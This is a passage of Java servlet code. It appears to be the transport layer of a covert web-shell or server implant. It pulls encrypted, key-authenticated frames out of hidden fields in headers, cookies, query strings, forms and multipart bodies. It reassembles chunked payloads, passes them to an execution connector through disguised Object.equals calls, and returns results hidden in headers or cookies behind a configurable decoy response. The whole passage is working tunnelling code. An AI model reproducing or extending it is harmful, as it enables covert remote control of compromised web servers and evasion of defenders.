        Object val = lookupMapIgnoreCase(map, name);
        if (val == null) {
            return false;
        }
        if (expected == null || expected.length() == 0) {
            return true;
        }
        return String.valueOf(val).indexOf(expected) >= 0;
    }

    protected static Object lookupMapIgnoreCase(java.util.Map map, String key) {
        if (map == null || key == null) return null;
        if (map.containsKey(key)) return map.get(key);
        java.util.Iterator it = map.entrySet().iterator();
        while (it.hasNext()) {
            java.util.Map.Entry e = (java.util.Map.Entry) it.next();
            if (e.getKey() != null && key.equalsIgnoreCase(String.valueOf(e.getKey()))) {
                return e.getValue();
            }
        }
        return null;
    }

    protected static boolean matchValue(String actual, String op, String expected) {
        if ("exists".equals(op)) return actual != null && actual.length() > 0;
        if (actual == null) return false;
        if ("exact".equals(op)) return actual.equals(expected);
        if ("prefix".equals(op)) return expected.length() == 0 || actual.startsWith(expected);
        return "contains".equals(op) && (expected.length() == 0 || actual.indexOf(expected) >= 0);
    }

    protected static byte[] readBody(HttpServletRequest req) throws IOException {
        return decodeConfiguredPayload(readStreamBody(req));
    }

    protected static byte[] readBodyTemplate(HttpServletRequest req) throws IOException {
        byte[] raw = readStreamBody(req);
        return raw == null ? null : decodeConfiguredPayload(extractAnchored(raw, cfgReqLeftAnchor, cfgReqRightAnchor));
    }

    protected static byte[] readBodyHeader(HttpServletRequest req) throws IOException {
        String value = req.getHeader(cfgRequestFieldName);
        return value == null || value.length() > 4096 ? null : decodeConfiguredPayload(utf8Bytes(value));
    }

    protected static byte[] readBodyCookie(HttpServletRequest req) throws IOException {
        javax.servlet.http.Cookie[] cookies = req.getCookies();
        for (int i = 0; cookies != null && i < cookies.length; i++) {
            if (cookies[i] != null && cfgRequestFieldName.equals(cookies[i].getName())) {
                String value = cookies[i].getValue();
                return value == null || value.length() > 4096 ? null : decodeConfiguredPayload(utf8Bytes(value));
            }
        }
        return null;
    }

    protected static byte[] readBodyQuery(HttpServletRequest req) throws IOException {
        String value = queryValue(req.getQueryString(), cfgRequestFieldName);
        return value == null || value.length() > 4096 ? null : decodeConfiguredPayload(utf8Bytes(value));
    }

    protected static byte[] readBodyForm(HttpServletRequest req) throws IOException {
        String contentType = req.getContentType();
        if (contentType != null && contentType.toLowerCase().indexOf("application/x-www-form-urlencoded") >= 0) {
            byte[] param = decodeFormParameter(req);
            if (param != null) return param;
        }
        byte[] raw = readStreamBody(req);
        if (raw == null) return decodeFormParameter(req);
        String text;
        try { text = new String(raw, "UTF-8"); } catch (Exception e) { return null; }
        String[] pairs = text.split("&");
        for (int i = 0; i < pairs.length; i++) {
            int eq = pairs[i].indexOf('=');
            String key = eq < 0 ? pairs[i] : pairs[i].substring(0, eq);
            if (cfgRequestFieldName.equals(urlDecode(key))) {
                return decodeConfiguredPayload(utf8Bytes(urlDecode(eq < 0 ? "" : pairs[i].substring(eq + 1))));
            }
        }
        return null;
    }

    private static byte[] decodeFormParameter(HttpServletRequest req) {
        String parameter = req.getParameter(cfgRequestFieldName);
        if (parameter == null) return null;
        byte[] value = decodeConfiguredPayload(utf8Bytes(parameter));
        return value != null && value.length >= NN_MIN_DUPLEX_UP_SIZE && value.length <= NN_MAX_FRAME_SIZE ? value : null;
    }

    protected static byte[] readBodyMultipart(HttpServletRequest req) throws IOException {
        String contentType = req.getContentType();
        if (contentType != null && contentType.toLowerCase().indexOf("multipart/form-data") >= 0) {
            byte[] part = readMultipartPart(req);
            if (part != null) return decodeConfiguredPayload(part);
        }
        byte[] raw = readStreamBody(req);
        return raw == null ? null : decodeConfiguredPayload(extractRawMultipartPart(raw, cfgRequestFieldName, contentType));
    }

    protected static byte[] decodeConfiguredPayload(byte[] value) {
        return value;
    }

    protected static byte[] decodeConfiguredPayloadBase64(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }

    protected static byte[] decodeConfiguredPayloadBase64Url(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64Url(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }

    protected static byte[] decodeConfiguredPayloadHex(byte[] value) {
        if (value == null) return null;
        try { return decodeHex(new String(value, "UTF-8"), -1); } catch (Exception ignored) { return null; }
    }

    private static byte[] readStreamBody(HttpServletRequest req) throws IOException {
        long len = req.getContentLength();
        boolean hasLen = len >= 0;
        if (!hasLen) {
            String h = req.getHeader("Content-Length");
            if (h != null && (h = h.trim()).length() > 0) {
                try { len = Long.parseLong(h); } catch (NumberFormatException ignored) { return null; }
                hasLen = true;
            }
        }
        if (hasLen && (len < NN_MIN_DUPLEX_UP_SIZE || len > cfgMaxEncodedBodyBytes)) return null;
        return readStreamCapped(req.getInputStream(), len > 0 && len < 65536 ? (int) len : 8192);
    }

    private static String urlDecode(String value) {
        try { return URLDecoder.decode(value, "UTF-8"); } catch (Exception e) { return value; }
    }

    protected static byte[] extractAnchored(byte[] raw, String left, String right) {
        if (raw == null) return null;
        byte[] leftBytes = left == null ? new byte[0] : utf8Bytes(left);
        byte[] rightBytes = right == null ? new byte[0] : utf8Bytes(right);
        int start = leftBytes.length == 0 ? 0 : indexOf(raw, leftBytes, 0);
        if (start < 0) return null;
        start += leftBytes.length;
        int end = rightBytes.length == 0 ? raw.length : indexOf(raw, rightBytes, start);
        return end < start ? null : Arrays.copyOfRange(raw, start, end);
    }

    protected static String queryValue(String query, String name) {
        if (query == null || name == null) return null;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                int eq = query.indexOf('=', start);
                boolean hasEq = eq >= 0 && eq < end;
                try {
                    if (name.equals(URLDecoder.decode(query.substring(start, hasEq ? eq : end), "UTF-8"))) {
                        return hasEq ? URLDecoder.decode(query.substring(eq + 1, end), "UTF-8") : "";
                    }
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return null;
    }

    private static boolean matchQuery(String query, String name, String op, String expected) {
        if (query == null || name == null) return false;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                int eq = query.indexOf('=', start);
                boolean hasEq = eq >= 0 && eq < end;
                try {
                    if (name.equals(URLDecoder.decode(query.substring(start, hasEq ? eq : end), "UTF-8"))
                            && matchValue(hasEq ? URLDecoder.decode(query.substring(eq + 1, end), "UTF-8") : "", op, expected)) {
                        return true;
                    }
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return false;
    }

    protected static byte[] extractRawMultipartPart(byte[] raw, String fieldName, String contentType) {
        if (raw == null || contentType == null) return null;
        int boundaryIndex = contentType.toLowerCase(Locale.ENGLISH).indexOf("boundary=");
        if (boundaryIndex < 0) return null;
        String boundary = contentType.substring(boundaryIndex + 9).trim();
        int semi = boundary.indexOf(';');
        if (semi >= 0) boundary = boundary.substring(0, semi).trim();
        if (boundary.length() >= 2 && boundary.charAt(0) == '"' && boundary.charAt(boundary.length() - 1) == '"') {
            boundary = boundary.substring(1, boundary.length() - 1);
        }
        byte[] marker;
        try { marker = ("--" + boundary).getBytes("ISO-8859-1"); } catch (Exception e) { return null; }
        byte[] sep = new byte[]{'\r', '\n', '\r', '\n'};
        String lowerName = fieldName.toLowerCase(Locale.ENGLISH);
        int cursor = 0;
        while (true) {
            int markerPos = indexOf(raw, marker, cursor);
            if (markerPos < 0) return null;
            int partStart = markerPos + marker.length;
            if (partStart + 1 < raw.length && raw[partStart] == '-' && raw[partStart + 1] == '-') return null;
            if (partStart + 1 < raw.length && raw[partStart] == '\r' && raw[partStart + 1] == '\n') partStart += 2;
            int headerEnd = indexOf(raw, sep, partStart);
            if (headerEnd < 0) return null;
            String headers;
            try { headers = new String(raw, partStart, headerEnd - partStart, "ISO-8859-1"); } catch (Exception e) { return null; }
            String disposition = null;
            String[] lines = headers.split("\\r\\n");
            for (int i = 0; i < lines.length; i++) {
                String lowerLine = lines[i].toLowerCase(Locale.ENGLISH);
                if (lowerLine.startsWith("content-disposition:")) disposition = lowerLine;
            }
            if (disposition != null && (disposition.indexOf("name=\"" + lowerName + "\"") >= 0
                    || disposition.indexOf("name=" + lowerName) >= 0)) {
                int bodyStart = headerEnd + 4;
                int bodyEnd = indexOf(raw, marker, bodyStart);
                if (bodyEnd < 0) return null;
                if (bodyEnd >= 2 && raw[bodyEnd - 2] == '\r' && raw[bodyEnd - 1] == '\n') bodyEnd -= 2;
                return Arrays.copyOfRange(raw, bodyStart, bodyEnd);
            }
            cursor = headerEnd + 4;
        }
    }

    private static int indexOf(byte[] haystack, byte[] needle, int from) {
        if (needle == null || needle.length == 0) return from;
        for (int i = from; i + needle.length <= haystack.length; i++) {
            int j = 0;
            while (j < needle.length && haystack[i + j] == needle[j]) j++;
            if (j == needle.length) return i;
        }
        return -1;
    }

    private static byte[] readStreamCapped(InputStream in, int initCap) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream(initCap);
        byte[] buf = new byte[8192];
        int total = 0;
        int n;
        while ((n = in.read(buf)) != -1) {
            total += n;
            if (total > cfgMaxEncodedBodyBytes) return null;
            out.write(buf, 0, n);
        }
        return total < NN_MIN_DUPLEX_UP_SIZE ? null : out.toByteArray();
    }

    private static byte[] readMultipartPart(HttpServletRequest req) {
        try {
            Object parts = req.getClass().getMethod("getParts", new Class[0]).invoke(req, new Object[0]);
            if (parts instanceof Iterable) {
                java.util.Iterator it = ((Iterable) parts).iterator();
                while (it.hasNext()) {
                    byte[] value = readPartObject(it.next());
                    if (value != null) return value;
                }
            }
        } catch (Exception ignored) {
        }
        try {
            Enumeration names = req.getAttributeNames();
            while (names != null && names.hasMoreElements()) {
                byte[] bytes = readPartObject(req.getAttribute(String.valueOf(names.nextElement())));
                if (bytes != null) return bytes;
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    private static byte[] readPartObject(Object part) throws Exception {
        if (part == null) return null;
        try {
            Object name = part.getClass().getMethod("getName", new Class[0]).invoke(part, new Object[0]);
            if (name != null && !cfgRequestFieldName.equals(name.toString())) return null;
        } catch (NoSuchMethodException ignored) {
        }
        Object stream = part.getClass().getMethod("getInputStream", new Class[0]).invoke(part, new Object[0]);
        return stream instanceof InputStream ? readStreamCapped((InputStream) stream, 8192) : null;
    }

    protected void handleNnep(HttpServletRequest httpReq, HttpServletResponse httpResp) throws IOException {
        if (streamRequest(httpReq)) {
            Object bridge = streamBridge;
            if (bridge != null) bridge.equals(new Object[]{"handle", httpReq, httpResp});
            return;
        }
        handleNnepPipeline(httpReq, httpResp);
    }

    protected boolean streamRequest(HttpServletRequest req) {
        Object bridge = streamBridge;
        return bridge != null && bridge.equals(new Object[]{"is_stream", req});
    }

    protected Object getConnector() throws Exception {
        Object shared = sharedConnector;
        if (shared != null && shared != connector) {
            connector = shared;
            return shared;
        }
        return connector;
    }

    private static int nowSeconds() {
        return (int) (System.currentTimeMillis() / 1000L);
    }

    private static byte[][] configuredKeys() {
        byte[] psk = decodeHex(cfgPskHex(), 32);
        if (psk == null) return null;
        byte[] siteBaseId = resolveSiteBaseId(psk, cfgSiteBaseIdHex());
        if (siteBaseId == null) return null;
        return keys(psk, siteBaseId);
    }

    protected boolean validUpgrade(byte[] wire) {
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE || wire.length > NN_MAX_FRAME_SIZE) return false;
        try {
            Object current = getConnector();
            if (current != null) {
                Object[] out = new Object[1];
                if (!current.equals(new Object[]{"_unpack", wire, Boolean.FALSE,
                        Integer.valueOf(nowSeconds()), "peek", out})
                        || !(out[0] instanceof Object[])) return false;
                Object[] frame = (Object[]) out[0];
                return ((Integer) frame[0]).intValue() == 1
                        && (((Integer) frame[1]).intValue() & 0x61) == 0;
            }
            byte[][] keys = configuredKeys();
            if (keys == null) return false;
            Object[] frame = unpackFrame(wire, false, keys, false);
            return frame != null && ((Integer) frame[0]).intValue() == 1
                    && (((Integer) frame[1]).intValue() & 0x61) == 0;
        } catch (Throwable error) {
            return false;
        }
    }

    protected boolean isUpgradeResponse(byte[] wire) {
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE || wire.length > NN_MAX_FRAME_SIZE) return false;
        byte[][] keys = configuredKeys();
        if (keys == null) return false;
        Object[] frame = unpackFrame(wire, true, keys, false);
        return frame != null && ((Integer) frame[0]).intValue() == 1;
    }

    protected boolean invokeUnary(byte[] body, byte[][] holder) {
        if (holder == null) return false;
        try {
            Object current = getConnector();
            if (current != null) {
                boolean handled = current.equals(new Object[]{"frame", body, holder,
                        Integer.valueOf(nowSeconds())});
                if (handled && holder[0] != null) return true;
            }
            byte[] response = handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
            if (response == null) return false;
            holder[0] = response;
            return true;
        } catch (Throwable error) {
            return false;
        }
    }

    private static int peekFrameFlags(byte[] wire) {
        try {
            byte[][] keys = configuredKeys();
            if (keys == null) return -1;
            Object[] frame = unpackFrame(wire, false, keys, false);
            return frame == null ? -1 : ((Integer) frame[1]).intValue();
        } catch (Throwable error) {
            return -1;
        }
    }

    private boolean dispatchBody(Object httpReq, Object httpResp, byte[] body) throws Exception {
        byte[][] holder = new byte[1][];
        int flags = peekFrameFlags(body);
        Object bridge = streamBridge;
        if (body != null && body.length >= NN_MIN_DUPLEX_UP_SIZE
                && body.length <= NN_MAX_FRAME_SIZE && (flags < 0 || (flags & 0x40) != 0)) {
            Object current = getConnector();
            if (bridge != null && current != null
                    && bridge.equals(new Object[]{"handle_duplex", body, httpReq, httpResp,
                            duplexFormat(), holder})) {
                if (holder[0] != null) writeConfiguredResponse((HttpServletResponse) httpResp, holder[0]);
                return true;
            }
            return false;
        }
        if (body == null || body.length < NN_MIN_FRAME_SIZE || body.length > NN_MAX_FRAME_SIZE) return false;
        if (flags >= 0 && (flags & 0x20) != 0) {
            byte[] response = handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
            if (response == null) return false;
            writeConfiguredResponse((HttpServletResponse) httpResp, response);
            return true;
        }
        if (!invokeUnary(body, holder) || holder[0] == null) return false;
        writeConfiguredResponse((HttpServletResponse) httpResp, holder[0]);
        return true;
    }

    protected void handleNnepStandalone(HttpServletRequest httpReq, HttpServletResponse httpResp) throws IOException {
        try {
            byte[] body = readBody(httpReq);
            if (body == null || body.length < NN_MIN_DUPLEX_UP_SIZE || body.length > NN_MAX_FRAME_SIZE || !dispatchBody(httpReq, httpResp, body)) {
                writeFallbackResponse(httpResp);
            }
        } catch (Throwable t) {
            if (!httpResp.isCommitted()) writeFallbackResponse(httpResp);
        }
    }

    protected void handleNnepPipeline(HttpServletRequest httpReq, HttpServletResponse httpResp) throws IOException {
        try {
            byte[] body = readBody(httpReq);
            if (body == null || body.length < NN_MIN_DUPLEX_UP_SIZE || body.length > NN_MAX_FRAME_SIZE) {
                writeNnepResponse(httpResp, 400, null);
            } else if (!dispatchBody(httpReq, httpResp, body)) {
                writeNnepResponse(httpResp, 403, null);
            }
        } catch (Throwable t) {
            if (!httpResp.isCommitted()) writeNnepResponse(httpResp, 500, null);
        }
    }

    protected static void writeFallbackResponse(HttpServletResponse resp) throws IOException {
        if (!resp.isCommitted()) resp.resetBuffer();
        resp.setStatus(cfgFallbackStatus);
        String contentType = cfgFallbackContentType;
        if (contentType != null && contentType.length() > 0) resp.setContentType(contentType);
        byte[] bytes = cfgFallbackBody == null ? new byte[0] : utf8Bytes(cfgFallbackBody);
        resp.setContentLength(bytes.length);
        if (bytes.length > 0) resp.getOutputStream().write(bytes);
        resp.flushBuffer();
    }

    private static void writeConfiguredResponse(HttpServletResponse resp, byte[] wire) throws IOException {
        writeResponseBody(resp, encodeConfiguredPayload(wire, null), cfgRespStatus);
    }

    protected static void writeConfiguredResponseTemplate(HttpServletResponse resp, byte[] wire) throws IOException {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        byte[] prefix = utf8Bytes(cfgRespTemplatePrefix);
        byte[] suffix = utf8Bytes(cfgRespTemplateSuffix);
        byte[] body = new byte[prefix.length + encoded.length + suffix.length];
        System.arraycopy(prefix, 0, body, 0, prefix.length);
        System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
        System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
        writeResponseBody(resp, body, cfgRespStatus);
    }

    private static byte[] handleChunkedFrame(Object[] rq, byte[][] keys, byte[] plain) {
        int comp = plain[6] & 255;
        int metaLen = plain[7] & 255;
        int chunkMeta = beInt(plain, 16);
        int chunkIndex = chunkMeta >>> 16;
        int totalChunks = chunkMeta & 65535;
        int totalPayloadLen = beInt(plain, 20);
        if (comp != 0 || metaLen != 0 || totalChunks < 1 || totalChunks > 300 || chunkIndex >= totalChunks
                || totalPayloadLen < NN_MIN_FRAME_SIZE || totalPayloadLen > 524288 || plain.length <= 56) {
            return bootstrapError(rq, keys, "chunk_invalid");
        }
        byte[] transferId = Arrays.copyOfRange(plain, 8, 16);
        byte[] digest = Arrays.copyOfRange(plain, 24, 56);
        byte[] payload = Arrays.copyOfRange(plain, 56, plain.length);
        byte[] assembled;
        Object[] transfers = frameTransfers();
        synchronized (transfers) {
            long now = System.currentTimeMillis();
            int slot = -1;
            int freeSlot = -1;
            for (int i = 0; i < transfers.length; i++) {
                Object[] t = (Object[]) transfers[i];
                if (t != null && now - ((Long) t[5]).longValue() > 60000L) {
                    transfers[i] = null;
                    t = null;
                }
                if (t == null) {
                    if (freeSlot < 0) freeSlot = i;
                } else if (slot < 0 && "f".equals(t[3]) && Arrays.equals((byte[]) t[0], transferId)) {
                    int[] meta = (int[]) t[2];
                    if (Arrays.equals((byte[]) t[1], digest) && meta[0] == totalChunks && meta[1] == totalPayloadLen) {
                        slot = i;
                    } else {
                        transfers[i] = null;
                        if (freeSlot < 0) freeSlot = i;
                    }
                }
            }
            if (slot < 0) {
                if (chunkIndex != 0 || freeSlot < 0) return bootstrapError(rq, keys, "chunk_invalid");
                slot = freeSlot;
                transfers[slot] = new Object[]{transferId, digest,
                        new int[]{totalChunks, totalPayloadLen, 0}, "f", new byte[totalChunks][], Long.valueOf(now)};
            }
            Object[] transfer = (Object[]) transfers[slot];
            transfer[5] = Long.valueOf(now);
            byte[][] chunks = (byte[][]) transfer[4];
            if (chunks[chunkIndex] != null && !Arrays.equals(chunks[chunkIndex], payload)) {
                transfers[slot] = null;
                return bootstrapError(rq, keys, "chunk_invalid");
            }
            chunks[chunkIndex] = payload;
            int total = 0;
            for (int i = 0; i < totalChunks; i++) {
                if (chunks[i] == null) {
                    byte[] ack = nnbs(8, 0);
                    ack[6] = (byte) (i >>> 8);
                    ack[7] = (byte) i;
                    return packFrame(0, 0x21, keys, rq, ack);
                }
                total += chunks[i].length;
            }
            transfers[slot] = null;
            if (total != totalPayloadLen) return bootstrapError(rq, keys, "chunk_invalid");
            assembled = new byte[totalPayloadLen];
            for (int i = 0, off = 0; i < totalChunks; i++) {
                System.arraycopy(chunks[i], 0, assembled, off, chunks[i].length);
                off += chunks[i].length;
            }
        }
        try {
            if (!MessageDigest.isEqual(digest, MessageDigest.getInstance("SHA-256").digest(assembled))) {
                return bootstrapError(rq, keys, "digest_mismatch");
            }
            byte[][] holder = new byte[1][];
            Object conn = sharedConnector;
            if (conn == null || !conn.equals(new Object[]{"frame", assembled, holder,
                    Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) || holder[0] == null) {
                return bootstrapError(rq, keys, "exec_failed");
            }
            return holder[0];
        } catch (Throwable error) {
            return bootstrapError(rq, keys, "exec_failed");
        }
    }

    private static Object[] frameTransfers() {
        synchronized (TRANSFERS) {
            if (frameTransfers == null) frameTransfers = new Object[8];
            return frameTransfers;
        }
    }

    private static Object[] respTransfers() {
        synchronized (TRANSFERS) {
            if (respTransfers == null) respTransfers = new Object[8];
            return respTransfers;
        }
    }

    private static byte[] pullStashedResponse(Object[] rq, byte[][] keys, byte[] plain) {
        if (plain.length != 18) return bootstrapError(rq, keys, "chunk_invalid");
        byte[] respId = Arrays.copyOfRange(plain, 6, 14);
        int offset = beInt(plain, 14);
        byte[] stored = null;
        int end = 0;
        Object[] transfers = respTransfers();
        synchronized (transfers) {
            long now = System.currentTimeMillis();
            for (int i = 0; i < transfers.length; i++) {
                Object[] entry = (Object[]) transfers[i];
                if (entry != null && now - ((Long) entry[2]).longValue() > 60000L) {
                    transfers[i] = null;
                    continue;
                }
                if (entry != null && Arrays.equals((byte[]) entry[0], respId)) {
                    byte[] data = (byte[]) entry[1];
                    if (offset < 0 || offset >= data.length) return bootstrapError(rq, keys, "chunk_invalid");
                    stored = data;
                    end = Math.min(offset + 1800, data.length);
                    entry[2] = Long.valueOf(now);
                    if (end >= data.length) transfers[i] = null;
                    break;
                }
            }
        }
        if (stored == null) return bootstrapError(rq, keys, "chunk_invalid");
        int sliceLen = end - offset;
        byte[] outPlain = nnbs(22 + sliceLen, 4);
        System.arraycopy(respId, 0, outPlain, 6, 8);
        putBeInt(outPlain, 14, stored.length);
        putBeInt(outPlain, 18, offset);
        System.arraycopy(stored, offset, outPlain, 22, sliceLen);
        return packFrame(0, 0x21, keys, rq, outPlain);
    }

    private static byte[] stashOversizedResponse(byte[] outWire) {
        byte[][] ks = configuredKeys();
        if (ks == null) return outWire;
        Object[] rq = unpackFrame(outWire, true, ks, false);
        if (rq == null) rq = unpackFrame(outWire, false, ks, false);
        if (rq == null || (((Integer) rq[1]).intValue() & 0x20) != 0) return outWire;
        byte[] respId = new byte[8];
        NN_RANDOM.nextBytes(respId);
        Object[] transfers = respTransfers();
        synchronized (transfers) {
            long now = System.currentTimeMillis();
            int slot = -1;
            int oldestSlot = 0;
            long oldestTime = Long.MAX_VALUE;
            for (int i = 0; i < transfers.length; i++) {
                Object[] entry = (Object[]) transfers[i];
                if (entry != null && now - ((Long) entry[2]).longValue() > 60000L) {
                    transfers[i] = null;
                    entry = null;
                }
                if (entry == null) {
                    if (slot < 0) slot = i;
                } else if (((Long) entry[2]).longValue() < oldestTime) {
                    oldestTime = ((Long) entry[2]).longValue();
                    oldestSlot = i;
                }
            }
            if (slot < 0) slot = oldestSlot;
            transfers[slot] = new Object[]{respId, outWire, Long.valueOf(now)};
        }
        int sliceLen = Math.min(1800, outWire.length);
        byte[] outPlain = nnbs(22 + sliceLen, 4);
        System.arraycopy(respId, 0, outPlain, 6, 8);
        putBeInt(outPlain, 14, outWire.length);
        putBeInt(outPlain, 18, 0);
        System.arraycopy(outWire, 0, outPlain, 22, sliceLen);
        return packFrame(0, 0x21, ks, rq, outPlain);
    }

    protected static void writeConfiguredResponseHeader(HttpServletResponse resp, byte[] wire) throws IOException {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null && wire.length >= NN_MIN_FRAME_SIZE) {
            wire = stashOversizedResponse(wire);
            encoded = encodeConfiguredPayload(wire, null);
        }
        if (encoded.length > 4096) {
            writeResponseBody(resp, new byte[0], 500);
            return;
        }
        resp.setHeader(cfgRespCarrierField, new String(encoded, "UTF-8"));
        writeResponseBody(resp, new byte[0], cfgRespStatus);
    }

    protected static void writeConfiguredResponseCookie(HttpServletResponse resp, byte[] wire) throws IOException {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null && wire.length >= NN_MIN_FRAME_SIZE) {
            wire = stashOversizedResponse(wire);
            encoded = encodeConfiguredPayload(wire, null);
        }
        if (encoded.length > 4096) {
            writeResponseBody(resp, new byte[0], 500);
            return;
        }
        resp.setHeader("Set-Cookie", cfgRespCarrierField + "=" + new String(encoded, "UTF-8") + "; Path=/; HttpOnly");
        writeResponseBody(resp, new byte[0], cfgRespStatus);
    }

    private static void writeResponseBody(HttpServletResponse resp, byte[] body, int status) throws IOException {
        if (!resp.isCommitted()) resp.resetBuffer();
        resp.setStatus(status);
        String contentType = cfgRespContentType;
        if (contentType != null && contentType.length() > 0) resp.setContentType(contentType);
        String[] headers = cfgRespHeaders;
        for (int i = 0; headers != null && i + 1 < headers.length; i += 2) resp.setHeader(headers[i], headers[i + 1]);
        // Use Servlet 2.0 containsHeader instead of Servlet 3.0 getHeader for Tomcat 5.5/6 compatibility.
        if (!cfgRespHasCacheControl && !resp.containsHeader("Cache-Control")) resp.setHeader("Cache-Control", "no-store");
        resp.setContentLength(body.length);
        if (body.length > 0) resp.getOutputStream().write(body);
        resp.flushBuffer();
    }

    protected static byte[] encodeConfiguredPayload(byte[] value, String encoding) {
        return value == null ? new byte[0] : value;
    }

    protected static byte[] encodeConfiguredPayloadBase64(byte[] value, String ignored) {
        return utf8Bytes(encodeB64(value, false));
    }

    protected static byte[] encodeConfiguredPayloadBase64Url(byte[] value, String ignored) {
        return utf8Bytes(encodeB64(value, true));
    }

    protected static byte[] encodeConfiguredPayloadHex(byte[] value, String ignored) {
        if (value == null) return new byte[0];
        byte[] out = new byte[value.length * 2];
        for (int i = 0; i < value.length; i++) {
            out[i * 2] = (byte) Character.forDigit((value[i] >>> 4) & 15, 16);
            out[i * 2 + 1] = (byte) Character.forDigit(value[i] & 15, 16);
        }
        return out;
    }

    protected static byte[] utf8Bytes(String value) {
        if (value == null) return null;
        try { return value.getBytes("UTF-8"); } catch (Exception e) { return new byte[0]; }
    }

    protected static void writeNnepResponse(HttpServletResponse resp, int status, byte[] body) throws IOException {
        if (!resp.isCommitted()) resp.resetBuffer();
        resp.setStatus(status);
        resp.setContentType("application/octet-stream");
        int len = body == null ? 0 : body.length;
        resp.setContentLength(len);
        if (len > 0) resp.getOutputStream().write(body);
        resp.flushBuffer();
    }
}
